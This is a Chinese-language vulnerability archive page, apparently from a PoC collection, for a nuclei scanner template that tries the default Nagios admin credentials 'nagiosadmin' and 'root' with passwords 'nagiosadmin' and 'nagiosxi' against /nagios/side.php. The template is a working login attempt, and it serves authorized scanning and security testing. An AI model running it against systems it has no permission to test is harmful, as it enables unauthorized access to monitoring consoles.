---
title: 'nagios-default-login: Nagios Default Login'
cve: ''
severity: 高危
type: ''
vendor: nagios
product: Nagios
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nagios/nagios-default-login.yaml
biupoc_url: https://poc.biu.life/ti/-P3cyUQs3x-Kn5gZAruFccybz6MYJgKrrbzHdaq9b0FqqPXwqnYA2Wj1LZ0t3_DyfSH2Q78X800
references:
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/nagios-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nagios/nagios-default-login.yaml
- https://support.nagios.com/forum/viewtopic.php?t=1175
- https://docs.redhat.com/en/documentation/red_hat_gluster_storage/3.1/html/administration_guide/sect-nagios_advanced_configuration
- https://hackerone.com/reports/1700896
- https://www.microfocus.com/documentation/open-enterprise-server/2023/mgmt_remotemgr_lx/nagios-config.html
- https://www.youtube.com/watch?v=SpTPhbu1hCU
- https://support.hpe.com/hpesc/public/docDisplay?docId=a00113960en_us&page=Change_the_Default_Nagios_Password.html&docLocale=en_US
- https://assets.nagios.com/downloads/nagiosxi/docs/How-to-Change-Default-Passwords-in-Nagios-XI-2024.pdf
- https://www.tenable.com/plugins/nessus/49773
- https://serverfault.com/questions/425808/i-cant-log-in-to-nagios-web-interface
- https://jackiechen.blog/2011/04/27/nagios-xi-some-tricks/
---

# nagios-default-login: Nagios Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-P3cyUQs3x-Kn5gZAruFccybz6MYJgKrrbzHdaq9b0FqqPXwqnYA2Wj1LZ0t3_DyfSH2Q78X800) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nagios
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nagios default admin credentials were discovered.

## PoC

```yaml
id: nagios-default-login

info:
  name: Nagios Default Login
  author: iamthefrogy
  severity: high
  description: Nagios default admin credentials were discovered.
  reference:
    - https://www.nagios.org
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: nagios,default-login,vuln

http:
  - raw:
      - |
        GET /nagios/side.php HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - nagiosadmin
        - root
      password:
        - nagiosadmin
        - nagiosxi
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - 'text/html'

      - type: word
        part: body
        words:
          - 'Current Status'
          - 'Reports'
        condition: and
# digest: 4b0a00483046022100ef297523d89ebd1a7cb6d8e4f8c4983ae880cc2fd9f90121e0e121957ed5b9f1022100a27ae15dea7a7c27b9f4ff4508837539a079ce4d745a66d81374bb0254b867fe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nagios-default-login-nagios-default-login.yaml`](../../pocs/2025/2025_nagios-default-login-nagios-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nagios/nagios-default-login.yaml
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/nagios-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nagios/nagios-default-login.yaml
- https://support.nagios.com/forum/viewtopic.php?t=1175
- https://docs.redhat.com/en/documentation/red_hat_gluster_storage/3.1/html/administration_guide/sect-nagios_advanced_configuration
- https://hackerone.com/reports/1700896
- https://www.microfocus.com/documentation/open-enterprise-server/2023/mgmt_remotemgr_lx/nagios-config.html
- https://www.youtube.com/watch?v=SpTPhbu1hCU
- https://support.hpe.com/hpesc/public/docDisplay?docId=a00113960en_us&page=Change_the_Default_Nagios_Password.html&docLocale=en_US
- https://assets.nagios.com/downloads/nagiosxi/docs/How-to-Change-Default-Passwords-in-Nagios-XI-2024.pdf
- https://www.tenable.com/plugins/nessus/49773
- https://serverfault.com/questions/425808/i-cant-log-in-to-nagios-web-interface
- https://jackiechen.blog/2011/04/27/nagios-xi-some-tricks/
